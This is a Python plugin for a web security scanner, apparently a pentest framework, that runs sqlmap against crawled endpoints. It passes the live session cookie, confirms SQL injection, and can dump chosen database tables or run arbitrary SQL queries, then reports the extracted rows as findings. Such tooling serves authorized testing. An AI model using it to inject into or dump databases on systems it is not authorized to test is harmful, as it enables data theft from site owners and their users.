"""Drive sqlmap instead of reimplementing it.

sqlmap keeps technique state per host, so it does not rediscover the filler, the
quote, the comment and the column count on every run. This module hands it the
endpoint, the live session cookie and a bounded set of options, then reads the
result back.

Environment:
  XHG_SQLMAP         path to sqlmap.py or the sqlmap binary
  XHG_SQLMAP_QUERY   run this SQL with --sql-query instead of dumping
  XHG_SQLMAP_EXTRA   extra arguments, split on spaces
  XHG_SQLMAP_TIMEOUT seconds per endpoint, default 240
  XHG_SQLI_TABLE     schema.table:col,col to dump
  XHG_SQLI_WHERE     condition for the dump
  XHG_SQLI_ROWS      not used; sqlmap dumps fully

Dumped rows are read from the CSV files sqlmap writes under the output folder.
"""

from __future__ import annotations

import csv
import os
import queue
import re
import shlex
import shutil
import subprocess
import sys
import threading
import time
from pathlib import Path
from urllib.parse import urlsplit

from core.poc_api import PocContext, PocPlugin, Status
from core.plugin_api import Severity

MAX_ENDPOINTS = 3
DETECT_TIMEOUT = 600
INJECTABLE_MARKERS = ("is vulnerable", "appears to be", "injection point")
MAX_LOG_LINES = 80

ANSI_RE = re.compile(r"\x1b\[[0-9;]*[A-Za-z]")
STAMP_RE = re.compile(r"^\[\d{1,2}:\d{2}:\d{2}\]")


def _env(name: str, default: str = "") -> str:
    return (os.environ.get(name) or default).strip()


def _timeout_limit() -> int:
    raw = _env("XHG_SQLMAP_TIMEOUT")
    if raw.isdigit():
        return max(30, int(raw))
    return DETECT_TIMEOUT


def _injectable(output: str) -> bool:
    low = output.lower()
    return any(marker in low for marker in INJECTABLE_MARKERS)


def _tool() -> list:
    explicit = _env("XHG_SQLMAP")
    if explicit:
        raw = explicit.strip().strip('"').strip("'")
        folder = Path(raw)
        if folder.is_dir():
            for name, via_python in (("sqlmap.py", True),
                                     ("sqlmap", False),
                                     ("sqlmap.exe", False)):
                target = folder / name
                if target.is_file():
                    return ([sys.executable, str(target)] if via_python
                            else [str(target)])
            return []
        if folder.is_file():
            if raw.lower().endswith(".py"):
                return [sys.executable, raw]
            return [raw]
        parts = [item.strip('"') for item in shlex.split(explicit, posix=False)]
        if parts and parts[0].lower().endswith(".py"):
            return [sys.executable] + parts
        return parts
    found = shutil.which("sqlmap")
    if found:
        return [found]
    for candidate in ("sqlmap.py", "sqlmap"):
        if Path(candidate).is_file():
            return [sys.executable, candidate]
    return []


def _artifact_dir(ctx: PocContext) -> Path:
    base = ctx.artifacts_dir
    if not base:
        raw = ctx.config.get("artifacts_dir")
        base = Path(raw) if raw else None
    folder = (Path(base) if base else Path("poc_out")) / "sqlmap"
    try:
        folder.mkdir(parents=True, exist_ok=True)
    except OSError:
        pass
    return folder


def _csv_snapshot(folder: Path) -> dict:
    stamp = {}
    for path in folder.rglob("*.csv"):
        try:
            info = path.stat()
        except OSError:
            continue
        stamp[path] = (info.st_mtime_ns, info.st_size)
    return stamp


def _rows_from(folder: Path, before: dict = None) -> list:
    lines = []
    for path in sorted(folder.rglob("*.csv")):
        if before is not None:
            try:
                info = path.stat()
            except OSError:
                continue
            if before.get(path) == (info.st_mtime_ns, info.st_size):
                continue
        try:
            with path.open("r", encoding="utf-8", errors="replace",
                           newline="") as handle:
                for row in csv.reader(handle):
                    if row:
                        lines.append(path.name + " :: " + " | ".join(row))
        except OSError:
            continue
        if len(lines) >= 200:
            break
    return lines


class SqlmapRun(PocPlugin):
    id = "poc.sqlmap"
    name = "sqlmap (delegated)"
    description = "Runs sqlmap on the crawled endpoints and reads its output back."
    version = "1.0.0"
    order = 44
    needs = ("crawl",)

    @property
    def timeout_seconds(self) -> float:
        """The engine must wait for every endpoint sqlmap may try."""
        return _timeout_limit() * MAX_ENDPOINTS + 60.0

    def run(self, ctx: PocContext) -> None:
        base = _tool()
        own = ctx.config.get("url") or ctx.target
        if not base:
            ctx.log("sqlmap: path kosong atau tidak valid; mencari di PATH "
                    "dan folder kerja")
            ctx.emit(
                title="sqlmap not found",
                severity=Severity.INFO, status=Status.OBSERVED, confidence="high",
                category="poc.sqli", url=str(own or ""),
                method="GET",
                description="Neither sqlmap on PATH nor sqlmap.py in the working "
                            "directory could be found.",
                impact="No delegated run.",
                remediation="Install sqlmap or set XHG_SQLMAP to its path.",
                cwe="CWE-89", owasp="A03:2021", tags=["sqli", "sqlmap"])
            return

        ctx.log("sqlmap: memakai " + " ".join(base))
        targets = [item.url for item in ctx.endpoints() if item.params]
        if isinstance(own, str) and own and own not in targets:
            targets.insert(0, own)

        for url in targets[:MAX_ENDPOINTS]:
            if self._run_one(ctx, base, url):
                return

        ctx.emit(
            title="sqlmap found no injection on the crawled endpoints",
            severity=Severity.INFO, status=Status.OBSERVED, confidence="medium",
            category="poc.sqli", url=str(own or ""), method="GET",
            description="sqlmap was run against every candidate endpoint and "
                        "reported nothing injectable.",
            impact="Nothing to extract.",
            remediation="Raise --level or --risk, or supply a login.",
            cwe="CWE-89", owasp="A03:2021", tags=["sqli", "sqlmap"])

    def _command(self, ctx: PocContext, base: list, url: str,
                 outdir: Path) -> list:
        parts = urlsplit(url)
        command = list(base) + [
            "-u", url,
            "--batch",
            "--flush-session",
            "--technique=BEU",
            "--level", "2",
            "--risk", "2",
            "--threads", "1",
            "--retries", "1",
            "--timeout", "20",
            "--output-dir", str(outdir),
        ]
        cookie = ctx.config.get("cookie")
        if cookie:
            command += ["--cookie", str(cookie)]
        for key, value in (ctx.config.get("headers") or {}).items():
            if key.lower() == "user-agent":
                command += ["--user-agent", str(value)]

        query = _env("XHG_SQLMAP_QUERY")
        wanted = _env("XHG_SQLI_TABLE")
        if query:
            command += ["--sql-query", query]
        elif wanted:
            chunk = wanted.split(";")[0]
            columns = ""
            if ":" in chunk:
                chunk, _, columns = chunk.partition(":")
            if "." in chunk:
                database, _, table = chunk.partition(".")
                command += ["-D", database.strip()]
            else:
                table = chunk
            if table.strip():
                command += ["-T", table.strip()]
            if columns:
                command += ["-C", columns.strip()]
            condition = _env("XHG_SQLI_WHERE")
            if condition:
                command += ["--where", condition]
            command += ["--dump"]

        extra = _env("XHG_SQLMAP_EXTRA")
        if extra:
            command += extra.split()
        if parts.scheme == "https":
            command += ["--force-ssl"]
        return command

    def _run_stream(self, ctx: PocContext, command: list, limit: int) -> tuple:
        """Run sqlmap, forward its progress to the log, and keep all output."""
        process = subprocess.Popen(
            command, stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
            stdin=subprocess.DEVNULL, text=True, encoding="utf-8",
            errors="replace", bufsize=1)
        lines = []
        box: "queue.Queue" = queue.Queue()

        def reader() -> None:
            try:
                for raw in process.stdout:
                    box.put(raw)
            except Exception:
                pass
            finally:
                box.put(None)

        threading.Thread(target=reader, name="sqlmap-reader", daemon=True).start()
        deadline = time.monotonic() + limit
        started = False
        shown = 0
        hidden = 0
        timed_out = False
        while True:
            left = deadline - time.monotonic()
            if left <= 0:
                timed_out = True
                break
            try:
                raw = box.get(timeout=left)
            except queue.Empty:
                timed_out = True
                break
            if raw is None:
                break
            lines.append(raw)
            cleaned = ANSI_RE.sub("", raw).strip()
            if not cleaned:
                continue
            if not started:
                if not STAMP_RE.match(cleaned):
                    continue
                started = True
            if shown >= MAX_LOG_LINES:
                hidden += 1
                continue
            shown += 1
            ctx.log("sqlmap: " + cleaned[:220])
        if timed_out:
            try:
                process.kill()
            except OSError:
                pass
        try:
            process.wait(timeout=5)
        except Exception:
            pass
        if timed_out:
            ctx.log(f"sqlmap: timeout setelah {limit} detik, proses dihentikan")
        if hidden:
            ctx.log(f"sqlmap: {hidden} baris lain tidak ditampilkan, lihat sqlmap.txt")
        return "".join(lines), timed_out

    def _run_one(self, ctx: PocContext, base: list, url: str) -> bool:
        outdir = _artifact_dir(ctx)
        limit = _timeout_limit()
        command = self._command(ctx, base, url, outdir)
        before = _csv_snapshot(outdir)
        ctx.log("sqlmap: menjalankan " + url)

        try:
            output, timed_out = self._run_stream(ctx, command, limit)
        except OSError as exc:
            ctx.log("sqlmap: gagal dijalankan: " + str(exc))
            ctx.emit(
                title="sqlmap could not be started",
                severity=Severity.INFO, status=Status.OBSERVED, confidence="high",
                category="poc.sqli", url=url, method="GET",
                evidence=" ".join(command) + "\n\n" + str(exc),
                description="The command was built but the process failed.",
                impact="No delegated run.",
                remediation="Check XHG_SQLMAP.",
                cwe="CWE-89", owasp="A03:2021", tags=["sqli", "sqlmap"])
            return True

        text = " ".join(command) + "\n\n" + output
        try:
            (outdir / "sqlmap.txt").write_text(text, "utf-8")
        except OSError:
            pass

        if timed_out:
            ctx.log(f"sqlmap: timeout {limit} detik di {url}; "
                    f"{len(output.splitlines())} baris output tersimpan")
            ctx.emit(
                title="sqlmap run timed out",
                severity=Severity.INFO, status=Status.OBSERVED, confidence="low",
                category="poc.sqli", url=url, method="GET",
                evidence=output[-2000:],
                description=f"sqlmap did not finish within {limit} seconds.",
                impact="Partial or no result.",
                remediation="Raise the sqlmap timeout field (XHG_SQLMAP_TIMEOUT), "
                            "or narrow with -p.",
                cwe="CWE-89", owasp="A03:2021", tags=["sqli", "sqlmap"])
            return True

        if not _injectable(output):
            ctx.log("sqlmap: tidak ada injeksi di " + url)
            return False

        payloads = [line.strip() for line in output.splitlines()
                    if "Payload:" in line][:6]
        rows = _rows_from(outdir, before)
        body = "\n".join(rows[:120])

        ctx.log("sqlmap: injeksi ditemukan di " + url)
        if rows:
            ctx.emit(
                title="sqlmap extracted rows",
                severity=Severity.CRITICAL, status=Status.CONFIRMED,
                confidence="high", category="poc.sqli", url=url, method="GET",
                evidence="\n".join(payloads) + "\n\n=== rows ===\n" + body,
                description="sqlmap confirmed the injection and dumped rows "
                            "through it.",
                impact="Data behind the endpoint is readable.",
                remediation="Prepared statements for every parameter.",
                cwe="CWE-89", owasp="A03:2021",
                tags=["sqli", "sqlmap", "dump"])
            return True

        ctx.emit(
            title="sqlmap confirmed an injection",
            severity=Severity.HIGH, status=Status.CONFIRMED, confidence="high",
            category="poc.sqli", url=url, method="GET",
            evidence="\n".join(payloads) or output[-2000:],
            description="sqlmap reported the parameter vulnerable; no dump was "
                        "requested for this run.",
            impact="The parameter reaches the query.",
            remediation="Prepared statements for every parameter.",
            cwe="CWE-89", owasp="A03:2021", tags=["sqli", "sqlmap"])
        return True
